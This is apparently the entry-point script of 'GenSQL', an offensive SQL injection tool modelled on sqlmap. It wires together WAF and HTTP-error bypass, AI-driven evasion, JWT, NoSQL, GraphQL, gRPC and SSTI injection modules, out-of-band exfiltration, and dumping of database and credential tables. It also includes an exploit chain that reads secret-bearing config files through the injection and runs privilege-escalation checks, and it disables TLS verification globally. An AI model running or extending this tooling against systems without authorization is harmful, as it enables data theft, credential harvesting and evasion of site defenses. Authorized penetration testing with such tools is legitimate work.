    banner_line("HTTP Error Bypass")
    info("Target: " + target)

    code = getattr(o, "bypass_code", None)
    engine = HTTPBypass(verbose=True)
    result = engine.auto_bypass(target, error_code=code)

    bypasses = result.get("bypasses", [])
    print()
    if bypasses:
        success("%d bypass technique(s) worked:" % len(bypasses))
        for b in bypasses:
            print(C.GRAY + "    %-30s" % b.get("technique", "?")
                  + C.CYAN + "HTTP " + str(b.get("status", "?"))
                  + C.GRAY + "  " + str(b.get("variant") or b.get("header") or "")
                  + C.RESET)
    else:
        error("No bypasses found for HTTP %d" % result.get("original_status", 0))

    stats = engine.get_stats()
    info("Attempts: %d  |  Succeeded: %d" % (stats["attempts"], stats["bypassed"]))


# ── Module initialisation ─────────────────────────────────────────────────────
def _init_modules(o):
    if getattr(o, "ai_evade", False) and AIPayloadEngine:
        conf.aiEngine = AIPayloadEngine(offline=True, dbms=getattr(conf, "dbms", None))
        info("AI evasion engine active  (offline)")

    if AsyncScanEngine and getattr(o, "speed", "normal") == "turbo":
        conf.asyncEngine = AsyncScanEngine(max_concurrent=100)
        info("Async turbo engine active")

    if getattr(o, "evade", False) or getattr(o, "ai_evade", False):
        if AIWAFBypass:
            conf.aiwafBypass = AIWAFBypass()
            info("AI WAF bypass active")

    if getattr(o, "auto_bypass", False) and HTTPBypass:
        conf.httpBypass = HTTPBypass(verbose=False)
        info("HTTP error bypass active  (403/404/429/503)")

    if getattr(o, "encoder_chain", None) and EncoderChain:
        conf.encoderChain = EncoderChain(o.encoder_chain.split(","))

    if getattr(o, "graphql", False) and GraphQLInj:
        conf.graphqlInj = GraphQLInj()
        info("GraphQL injector active")

    if getattr(o, "nosql", False) and NoSQLInj:
        conf.nosqlInj = NoSQLInj(db_type=getattr(o, "nosql_type", "mongodb"))
        info("NoSQL injector active")

    if getattr(o, "jwt", False) and JWTAttacker:
        conf.jwtAttacker = JWTAttacker()
        info("JWT attack suite active")

    if getattr(o, "grpc", False) and GRPCInj:
        conf.grpcInj = GRPCInj()
        info("gRPC injector active")

    if getattr(o, "ssti", False) and AdvSSTI:
        conf.sstiScanner = AdvSSTI()
        info("SSTI scanner active")

    if getattr(o, "cloud", False) and CloudInj:
        conf.cloudInj = CloudInj(provider=getattr(o, "provider", "auto"),
                                  ssrf_metadata=getattr(o, "ssrf_meta", False))
        info("Cloud injector active")

    if getattr(o, "recon", False) and DeepRecon:
        conf.deepRecon = DeepRecon(
            wayback=getattr(o, "wayback", False),
            js_analysis=getattr(o, "js", False),
            subdomain_enum=getattr(o, "subdomains", False))
        info("Deep recon active")

    if getattr(o, "mine", False) and ParamMiner:
        conf.paramMiner = ParamMiner(swagger_url=getattr(o, "swagger_url", None))
        info("Param miner active")

    if getattr(o, "exploit", False) and ExploitChain:
        conf.exploitChain = ExploitChain(
            harvest_creds=getattr(o, "harvest", False),
            privesc=getattr(o, "privesc", False))
        info("Exploit chain active")

    if getattr(o, "oob", False) and OOBExfil:
        conf.oobExfil = OOBExfil(
            domain=getattr(o, "oob_host", None),
            listen_port=getattr(o, "oob_port", 0))
        info("OOB exfiltration active")

    if getattr(o, "report", None) and ReportEngine:
        conf.reportEngine = ReportEngine(
            html_path=o.report,
            json_path=getattr(o, "report_json", None),
            cvss4=getattr(o, "cvss", False))
        info("Report engine active → %s" % o.report)

    if getattr(o, "live", False):
        try:
            from lib.report.dashboard import Dashboard
            conf.dashboard = Dashboard(port=getattr(o, "live_port", 7474))
            conf.dashboard.start()
            info("Live dashboard → http://127.0.0.1:%d" % getattr(o, "live_port", 7474))
        except Exception as ex:
            warn("Dashboard unavailable: %s" % str(ex)[:60])


# ── Advanced dump runner ──────────────────────────────────────────────────────
_DUMP_DBMS_ALIASES = (
    ("microsoft sql server", "mssql"),
    ("mssql", "mssql"),
    ("postgresql", "postgresql"),
    ("postgres", "postgresql"),
    ("oracle", "oracle"),
    ("sqlite", "sqlite"),
    ("mariadb", "mysql"),
    ("mysql", "mysql"),
)


def _dump_dbms_name(name):
    # type: (object) -> str
    """Map the engine's DBMS name to a key in the dump engine's payload table."""
    value = str(name or "").strip().lower()
    for alias, key in _DUMP_DBMS_ALIASES:
        if value.startswith(alias):
            return key
    return "mysql"


def _run_adv_dump(o):
    """Run the advanced dump engine after a confirmed injection scan."""
    if not AdvDumpEngine:
        warn("Advanced dump engine not available"); return

    url = getattr(conf, "url", None)
    if not url:
        return

    # The engine's own dump already wrote the data. Running the advanced pass on
    # top of it would print a second, possibly smaller, summary over a good dump,
    # so only do it when the user asked for a mode the engine does not offer.
    advanced_requested = any(
        getattr(o, name, False) for name in
        ("blind", "bitwise", "parallel", "resume", "force_dump", "creds")
    )
    try:
        from lib.core.data import kb as _kb
        engine_dumped = bool(getattr(_kb, "dataOutputFlag", False))
    except Exception:
        engine_dumped = False
    if engine_dumped and not advanced_requested:
        return

    # Guard: only dump after confirmed injection
    if not getattr(o, "force_dump", False):
        try:
            from lib.core.data import kb as _kb
            injections = list(_kb.get("injections") or [])
            if not injections:
                warn("No injection confirmed — skipping dump  (use --force-dump to override)")
                return
            success("%d injection vector(s) confirmed — starting advanced dump" % len(injections))
        except Exception:
            pass

    # Technique selection
    technique = "auto"
    if getattr(o, "blind",   False): technique = "blind"
    if getattr(o, "bitwise", False): technique = "bitwise"
    if getattr(o, "dump",    False) and not technique: technique = "auto"

    # The DBMS the scan identified beat the configured default (which is empty
    # unless the user passed --dbms); a wrong key here selects the wrong
    # payloads and the dump silently returns no tables.
    try:
        from lib.core.data import kb as _kb
        detected = getattr(_kb, "dbms", None)
    except Exception:
        detected = None
    dbms = _dump_dbms_name(detected or getattr(conf, "dbms", None))
    checkpoint = "gensql_dump.checkpoint" if getattr(o, "resume", False) else None

    # The dump engine probes the working boundary itself: the scan's prefix can
    # hold engine placeholders, so it is only a hint. The parameter name it does know.
    prefix, suffix, param = "'", "-- -", "id"
    try:
        from lib.core.data import kb as _kb
        point = list(_kb.get("injections") or [])[0]
        param = getattr(point, "parameter", None) or param
    except Exception:
        pass

    dump = AdvDumpEngine(
        dbms=dbms,
        threads=getattr(o, "threads", 4),
        chunk_size=getattr(o, "chunk", 50),
        delay=0,  # conf.timeSec is the time-based test delay, not a request throttle
        verbose=True,
        checkpoint_file=checkpoint,
        prefix=prefix,
        suffix=suffix,
    )

    # Build requester from real URL + session cookies
    def _make_req(base_url, param_name=None):
        import urllib.request, urllib.error, urllib.parse, ssl, socket

        parsed = urllib.parse.urlparse(base_url)
        qs     = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        param  = param_name or (list(qs.keys())[0] if qs else "id")

        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False  # gensql-defense: ignore-line CRYPTO-TLS-VERIFY-OFF  (attack engine: targets often use self-signed certs)
        ctx.verify_mode = ssl.CERT_NONE  # gensql-defense: ignore-line CRYPTO-TLS-VERIFY-OFF  (attack engine: targets often use self-signed certs)
        try: ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
        except Exception: pass

        cookie_hdr = ""
        try:
            for src in (getattr(conf, "httpHeaders", {}),
                        {"Cookie": getattr(conf, "cookie", "")}):
                c = src.get("Cookie", "") or src.get("cookie", "")
                if c: cookie_hdr = c; break
        except Exception: pass

        ua = "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0"

        def req(payload):
            nq = {k: v[0] for k, v in qs.items()}
            nq[param] = payload
            test_url = urllib.parse.urlunparse(
                parsed._replace(query=urllib.parse.urlencode(nq)))
            r = urllib.request.Request(test_url)
            r.add_header("User-Agent", ua)
            r.add_header("Accept", "text/html,*/*")
            if cookie_hdr: r.add_header("Cookie", cookie_hdr)
            old = socket.getdefaulttimeout()
            socket.setdefaulttimeout(8)
            try:
                with urllib.request.urlopen(r, context=ctx, timeout=8) as resp:
                    return resp.status, resp.read(512000).decode("utf-8", errors="replace")
            except urllib.error.HTTPError as e:
                return e.code, ""
            except Exception:
                return 0, ""
            finally:
                socket.setdefaulttimeout(old)
        return req, param

    req_fn, _first_param = _make_req(url, param)
    info("Dump param: %r | DBMS: %s | Technique: %s" % (param, dbms, technique))
    dump.set_requester(req_fn)

    # Wrap with bypass if requested
    if getattr(o, "auto_bypass", False) and HTTPBypass:
        bp = HTTPBypass(verbose=False)
        orig = dump.requester
        def _bp_req(p):
            code, body = orig(p)
            if code in (403, 404, 429, 503):
                info("HTTP %d during dump — trying bypass..." % code)
                r = bp.best_bypass(url, error_code=code)
                if r: info("Bypass: " + r.get("technique", "?"))
            return code, body
        dump.set_requester(_bp_req)

    # Run
    if getattr(o, "creds", False):
        info("Targeting credential tables...")
        creds = dump.dump_credentials()
        info("Credential entries found: %d" % len(creds))

    tbl  = getattr(o, "table", None)
    cols = ([c.strip() for c in o.columns.split(",")]
            if getattr(o, "columns", None) else None)

    if tbl:
        dump.dump_table(tbl, cols, technique=technique, hex_encode=getattr(o, "hex", False))
    elif getattr(o, "dump", False):
        tables = dump.get_tables()
        if tables:
            info("Tables found: %s" % ", ".join(tables))
            tbl_cols = {t: dump.get_columns(t) or ["*"] for t in tables}
            if getattr(o, "parallel", False):
                dump.dump_all_tables(tbl_cols, technique=technique)
            else:
                for t, c in tbl_cols.items():
                    dump.dump_table(t, c, technique=technique,
                                    hex_encode=getattr(o, "hex", False))
        else:
            warn("Could not enumerate tables — try --table users")

    dump.print_summary()

    out = getattr(o, "out", None)
    if out and dump._results:
        ext = os.path.splitext(out)[1].lower()
        path_out = None
        if ext == ".html":   path_out = dump.export_html(out)
        elif ext == ".json": path_out = dump.export_json(out)
        elif ext == ".sql":
            for t in dump._results: path_out = dump.export_sql(t, out)
        else:
            for t in dump._results: path_out = dump.export_csv(t, out)
        if path_out:
            success("Dump saved → %s" % path_out)

    # Hash identification on found data
    if HashIdentifier and dump._results:
        hid = HashIdentifier()
        for tbl_name, rows in dump._results.items():
            for row in rows:
                for k, v in row.items():
                    if k.startswith("__"): continue
                    found = hid.identify_all(str(v))
                    for h in found:
                        if h["confidence"] >= 75:
                            info("Hash detected in %s.%s : %s  [%s, %d%% confidence]"
                                 % (tbl_name, k, h["hash"][:20] + "...",
                                    h["type"], h["confidence"]))


def _run_exploit_chain(o):
    """Run the post-exploitation chain (--exploit) against the first confirmed injection point.

    Reads common credential-bearing files through the injection and, with --privesc, runs the
    privilege checks. Every claim comes from the target's own response: a file counts as read
    only when the response carries that file's real content, not an application page.
    """

    from lib.core.common import Backend

    injections = list(kb.get("injections") or [])
    if not injections:
        warn("Exploit chain: no confirmed injection point — nothing to chain")
        return

    url = getattr(conf, "url", None)
    place, parameter = injections[0].place, injections[0].parameter
    if not url or not parameter:
        return

    dbms = str(Backend.getIdentifiedDbms() or "").lower()
    chain = conf.exploitChain
    info("running the post-exploitation chain on %s parameter '%s' (%s)" % (place, parameter, dbms or "unknown back-end"))

    files = chain.harvest_config_files(url, parameter, dbms=dbms or "mysql")
    for item in files:
        info("chain read '%s' and found %d secret(s)" % (item["file"], len(item["creds"])))

    if getattr(o, "privesc", False):
        for check in chain.privesc_checks(url, parameter, dbms=dbms or "mysql"):
            info("privilege check '%s' sent" % check["check"])

    report = chain.build_chain_report()
    if report["chains_executed"]:
        success("exploit chain: %d step(s) succeeded, %d credential(s) recovered"
                % (len(report["chains_executed"]), report["credentials_found"]))
    else:
        warn("exploit chain: no step succeeded (no config file content came back; try --file-read)")


# ── Finalise ──────────────────────────────────────────────────────────────────
def _finalize(o):
    # Run advanced dump after scan
    if getattr(o, "dump", False) or getattr(o, "creds", False) or getattr(o, "table", None):
        try: _run_adv_dump(o)
        except Exception as ex: warn("Dump error: %s" % str(ex)[:80])

    if getattr(o, "exploit", False) and getattr(conf, "exploitChain", None):
        try: _run_exploit_chain(o)
        except Exception as ex: warn("Exploit chain error: %s" % str(ex)[:80])

    if hasattr(conf, "reportEngine"):
        try: conf.reportEngine.finalize(); success("Reports written")
        except Exception: pass

    if hasattr(conf, "dashboard"):
        try: conf.dashboard.stop()
        except Exception: pass


# ── Main ──────────────────────────────────────────────────────────────────────
def main():
    """GenSQL v2.0.0 — by Jeevraj"""

    # 0. Route subcommands and remap -t → -u
    sys.argv = _subcommand_translate(sys.argv)

    # 1. Wizard
    if "--wizard" in sys.argv:
        try:
            extra = _wizard()
            if extra:
                sys.argv = [sys.argv[0]] + extra + [
                    a for a in sys.argv[1:] if a != "--wizard"]
            else:
                sys.exit(0)
        except (KeyboardInterrupt, EOFError):
            print(); sys.exit(0)

    # 2. Parse GenSQL args
    o, _parser = _parse_args()

    # Show version
    if getattr(o, "version", False):
        print("GenSQL v2.0.0 by Jeevraj"); sys.exit(0)

    # 3. Apply profile
    if getattr(o, "profile", None):
        _apply_profile(o.profile, o)

    # 4. Standalone bypass (no scan needed)
    if getattr(o, "target", None) and "--adv-dump" not in sys.argv:
        bypass_only = any(getattr(o, f, False)
                          for f in ("auto_bypass", "bypass_code"))
        if bypass_only and not any(f in sys.argv for f in
                                    ("-u","--target","--dump","--level")):
            _run_standalone_bypass(o); return

    # 5. Translate GenSQL flags → core engine argv
    extra_core = _map_to_core_flags(o)

    # 6. Strip GenSQL flags from argv before core parser runs
    clean_argv = _strip_gensql_args(sys.argv)
    i = 0
    while i < len(extra_core):
        flag = extra_core[i]
        if flag.startswith("-"):
            if flag not in clean_argv:
                clean_argv.append(flag)
                if i + 1 < len(extra_core) and not extra_core[i + 1].startswith("-"):
                    clean_argv.append(extra_core[i + 1])
                    i += 1
            else:
                if i + 1 < len(extra_core) and not extra_core[i + 1].startswith("-"):
                    i += 1
        else:
            if flag not in clean_argv:
                clean_argv.append(flag)
        i += 1
    sys.argv = clean_argv

    try:
        dirtyPatches()
        resolveCrossReferences()
        checkEnvironment()
        setPaths(modulePath())

        printBanner(no_banner=getattr(o, "no_banner", False))

        args = cmdLineParser()
        cmdLineOptions.update(args.__dict__ if hasattr(args, "__dict__") else args)
        initOptions(cmdLineOptions)

        if checkPipedInput():
            conf.batch = True

        if conf.get("api"):
            from lib.utils.api import StdDbOut, setRestAPILog
            sys.stdout = StdDbOut(conf.taskid, messagetype="stdout")
            sys.stderr = StdDbOut(conf.taskid, messagetype="stderr")
            setRestAPILog()

        # Disable SSL cert verification globally
        try:
            import ssl as _ssl
            _ssl._create_default_https_context = _ssl._create_unverified_context
        except Exception:
            pass

        # Auto-accept cookies in batch mode
        try:
            if conf.get("batch") or "--batch" in sys.argv:
                conf.getCookies = True
        except Exception:
            pass

        conf.showTime = True

        # GenSQL legal notice (shorter, different from gensql)
        dataToStdout(
            C.GRAY + "\n  [" + C.YELLOW + "LEGAL" + C.GRAY + "] "
            + C.WHITE + LEGAL_DISCLAIMER + C.RESET + "\n\n",
            forceOutput=True)

        dataToStdout(
            C.GRAY + "  [" + C.CYAN + "START" + C.GRAY + "] "
            + C.WHITE + time.strftime("%Y-%m-%d %H:%M:%S") + C.RESET + "\n\n",
            forceOutput=True)

        init()
        _init_modules(o)

        # Recon phase
        if getattr(o, "recon", False) and hasattr(conf, "deepRecon"):
            url = getattr(conf, "url", None)
            if url:
                m = re.search(r"https?://([^/]+)", url)
                if m:
                    try:
                        findings = conf.deepRecon.generate_recon_report(m.group(1))
                        for key, label in [
                            ("technologies", "Tech"),
                            ("subdomains",   "Subdomains"),
                            ("api_endpoints","API endpoints"),
                        ]:
                            v = findings.get(key)
                            if v:
                                info("%s: %s" % (
                                    label,
                                    ", ".join(v) if isinstance(v, list) else str(v)))
                    except Exception as ex:
                        warn("Recon: %s" % str(ex)[:60])

        if not conf.updateAll:
            if conf.smokeTest:
                from lib.core.testing import smokeTest
                os._exitcode = 1 - (smokeTest() or 0)
            elif conf.vulnTest:
                from lib.core.testing import vulnTest
                os._exitcode = 1 - (vulnTest() or 0)
            else:
                from lib.controller.controller import start
                if conf.profile:
                    from lib.core.profiling import profile; profile()
                else:
                    try:
                        if conf.crawlDepth and conf.bulkFile:
                            for i, tgt in enumerate(getFileItems(conf.bulkFile)):
                                try:
                                    kb.targets = OrderedSet()
                                    if not re.search(r"(?i)\Ahttp[s]*://", tgt):
                                        tgt = "https://" + tgt
                                    info("Crawling (%d): %r" % (i + 1, tgt))
                                    crawl(tgt)
                                except Exception as ex:
                                    if not isinstance(ex, GensqlUserQuitException):
                                        error("Crawl: %s" % getSafeExString(ex))
                                    else: raise
                                else:
                                    if kb.targets: start()
                        else:
                            start()
                    except Exception as ex:
                        os._exitcode = 1
                        if "can't start new thread" in getSafeExString(ex):
                            fatal("Cannot start threads"); raise SystemExit
                        else: raise

    except GensqlUserQuitException:
        if not conf.batch: warn("Scan aborted by user")
    except (GensqlSilentQuitException, bdb.BdbQuit): pass
    except GensqlShellQuitException: cmdLineOptions.gensqlShell = False
    except GensqlBaseException as ex:
        fatal(getSafeExString(ex)); os._exitcode = 1; raise SystemExit
    except KeyboardInterrupt:
        try: print()
        except IOError: pass
    except EOFError:
        print(); warn("EOF — exiting")
    except SystemExit as ex:
        os._exitcode = ex.code or 0
    except Exception:
        print()
        errMsg = unhandledExceptionMessage()
        excMsg = traceback.format_exc()
        os._exitcode = 255
        errMsg = maskSensitiveData(errMsg)
        excMsg = maskSensitiveData(excMsg)
        fatal(errMsg)
        dataToStdout(setColor(excMsg.strip(), level=logging.CRITICAL) + "\n")
        if not codeIsModified():
            createGithubIssue(errMsg, excMsg)
    finally:
        kb.threadContinue = False
        try: _finalize(o)
        except Exception: pass
        if (getDaysFromLastUpdate() or 0) > LAST_UPDATE_NAGGING_DAYS:
            warn("GenSQL update available — git pull")
        if conf.get("reportCollector") is not None:
            try:
                from lib.utils.api import writeReportJson
                writeReportJson(conf.reportCollector, conf.reportJson)
            except Exception: pass
            finally:
                try: conf.reportCollector.disconnect()
                except Exception: pass
        if conf.get("showTime"):
            dataToStdout(
                C.GRAY + "\n  [" + C.CYAN + "DONE" + C.GRAY + "]  "
                + C.WHITE + time.strftime("%Y-%m-%d %H:%M:%S")
                + C.RESET + "\n\n",
                forceOutput=True)
        kb.threadException = True
        for tmpDir in conf.get("tempDirs", []):
            for pfx in (MKSTEMP_PREFIX.IPC, MKSTEMP_PREFIX.TESTING,
                        MKSTEMP_PREFIX.COOKIE_JAR, MKSTEMP_PREFIX.BIG_ARRAY):
                for fp in glob.glob(os.path.join(tmpDir, "%s*" % pfx)):
                    try: os.remove(fp)
                    except OSError: pass
        if conf.get("hashDB"): conf.hashDB.flush(); conf.hashDB.close()
        if conf.get("harFile"):
            try:
                with openFile(conf.harFile, "w+") as f:
                    json.dump(conf.httpCollector.obtain(), fp=f, indent=4,
                              separators=(",", ": "))
            except GensqlBaseException: pass
        if conf.get("api"): conf.databaseCursor.disconnect()
        if conf.get("dumper"): conf.dumper.flush()
        _ = time.time()
        while threading.active_count() > 1 and (time.time() - _) < THREAD_FINALIZATION_TIMEOUT:
            time.sleep(0.01)
        if cmdLineOptions.get("gensqlShell"):
            cmdLineOptions.clear(); conf.clear(); kb.clear()
            conf.disableBanner = True; main()


if __name__ == "__main__":
    # -hh means "full engine option list". The GenSQL parser below would read it
    # as -h and print the short help, so hand it to the engine parser alone.
    if "-hh" in sys.argv[1:]:
        from lib.parse.cmdline import cmdLineParser
        cmdLineParser([sys.argv[0], "-hh"])
        raise SystemExit(0)

    # No arguments (or --menu): show the Attack / Defense menu. Every argument
    # path below is untouched, so "python gensql.py -u URL ..." behaves exactly
    # as it always has.
    if len(sys.argv) == 1 or sys.argv[1] in ("--menu", "menu"):
        try:
            from menu import main as _menu_main
        except ImportError:
            _menu_main = None
        if _menu_main is not None:
            sys.exit(_menu_main([]))

    try:
        main()
    except KeyboardInterrupt:
        pass
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
    finally:
        if threading.active_count() > 1:
            os._exit(getattr(os, "_exitcode", 0))
        else:
            sys.exit(getattr(os, "_exitcode", 0))
else:
    __import__("lib.controller.controller")
    from lib.utils.library import scan, scanFromRequest, GensqlError

__all__ = ["scan", "scanFromRequest", "GensqlError"]
